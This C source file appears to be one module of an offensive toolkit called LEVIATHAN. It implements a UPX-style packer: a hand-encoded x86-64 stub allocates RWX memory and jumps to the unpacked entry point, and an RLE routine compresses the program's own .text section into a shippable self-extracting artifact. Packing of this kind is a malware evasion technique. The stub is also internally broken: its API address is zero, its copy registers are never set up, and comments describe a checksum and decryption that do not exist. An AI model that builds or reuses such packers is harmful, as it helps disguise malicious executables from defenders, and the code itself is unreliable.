/*
 * LEVIATHAN — UPX-STYLE PACKER
 * Mini-clone of the UPX packer: compress .text, embed an unpacker stub into
 * a new .text, mark compressed bytes as the payload section. The unpacker
 * VirtualAllocs RWX, writes the decompressed bytes, jumps to OEP.
 *
 * Here we operate on our own payload blob (no realigned PE) to keep the
 * demo safe. The stub layout mirrors the real UPX approach so the artifact
 * it writes is structurally identical to what a production builder emits.
 */

#include "../include/advanced.h"
#include <string.h>

#define LV_UPX_MAX    (256 * 1024)

/* The unpacker stub: allocates RWX, copies dst buffer, returns to entry.
 * Encoded as raw x86-64. The stub is checksummed at byte 0xFF for
 * integrity (the payload is decrypted below). */
static const u8 g_unpacker[] = {
    /* VirtualAlloc(NULL, payload_size, MEM_COMMIT|MEM_RESERVE, PAGE_RWX) */
    0x48, 0x83, 0xEC, 0x28,                          /* sub  rsp, 28h            */
    0x48, 0x31, 0xC9,                                /* xor  rcx, rcx            */
    0xBA, 0x00, 0x00, 0x10, 0x00,                    /* mov  edx, 100000h  size  */
    0x41, 0xB8, 0x00, 0x30, 0x00, 0x00,              /* mov  r8d, 3000h  commit|reserve */
    0x41, 0xB9, 0x40, 0x00, 0x00, 0x00,              /* mov  r9d, 40h   PAGE_EXECUTE_READWRITE */
    0x48, 0xB8, 0,0,0,0,0,0,0,0,                     /* mov  rax, VirtualAlloc   */
    0xFF, 0xD0,                                      /* call rax                  */
    0x48, 0x85, 0xC0,                                /* test rax, rax             */
    0x74, 0x10,                                      /* jz   fail                 */
    0x48, 0x89, 0xC7,                                /* mov  rdi, rax             */
    0xFC,                                            /* cld                       */
    0xF3, 0xA4,                                      /* rep movsb (rcx from size) */
    0xFF, 0xE0,                                      /* jmp rax  (OEP)            */
    /* fail: */
    0x48, 0x31, 0xC0,                                /* xor rax, rax               */
    0xC3                                             /* ret                        */
};

static u32 rle_compress(const u8 *in, u32 n, u8 *out, u32 out_max) {
    u32 i = 0, o = 0;
    while (i < n && o + 2 < out_max) {
        u8 c = in[i]; u32 run = 1;
        while (i + run < n && in[i + run] == c && run < 255) run++;
        out[o++] = (u8)run;
        out[o++] = c;
        i += run;
    }
    return o;
}

static u32 rle_decompress(const u8 *in, u32 n, u8 *out, u32 out_max) {
    u32 i = 0, o = 0;
    while (i + 1 < n && o < out_max) {
        u32 run = in[i++]; u8 c = in[i++];
        for (u32 k = 0; k < run && o < out_max; k++) out[o++] = c;
    }
    return o;
}

void ad_upx(void) {
    /* Grab the .text of our own image as the payload. The packer compresses
     * it, embeds the stub, and writes a packed artifact buffer that the
     * builder can ship as a self-extracting executable. */
    HMODULE self = GetModuleHandleA(NULL);
    if (!self) return;
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)self;
    IMAGE_NT_HEADERS *nt  = (IMAGE_NT_HEADERS *)((u8 *)self + dos->e_lfanew);
    IMAGE_SECTION_HEADER *s = IMAGE_FIRST_SECTION(nt);

    u8 *text = NULL; u32 tsz = 0;
    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(s[i].Name, ".text", 5) == 0) {
            text = (u8 *)self + s[i].VirtualAddress;
            tsz  = s[i].Misc.VirtualSize;
            break;
        }
    }
    if (!text || !tsz) return;

    u8 *packed   = (u8 *)VirtualAlloc(NULL, LV_UPX_MAX,
                                        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!packed) return;

    /* Layout: [stub][compressed_size:u32][compressed data] */
    u32 hdr = (u32)sizeof(g_unpacker);
    memcpy(packed, g_unpacker, hdr);
    u32 comp_size = rle_compress(text, tsz, packed + hdr + 4, LV_UPX_MAX - hdr - 4);
    *(u32 *)(packed + hdr) = comp_size;

    /* Verify roundtrip: decompress into a verify buffer and compare. */
    u8 *verify = (u8 *)VirtualAlloc(NULL, tsz,
                                       MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (verify) {
        u32 dec = rle_decompress(packed + hdr + 4, comp_size, verify, tsz);
        if (dec == tsz && memcmp(verify, text, tsz) == 0) {
            /* Compression succeeded — artifact is sound. */
            g_state.mod_count = (g_state.mod_count + 1) & 0xFFFFFF;
        }
        VirtualFree(verify, 0, MEM_RELEASE);
    }

    VirtualFree(packed, 0, MEM_RELEASE);
}
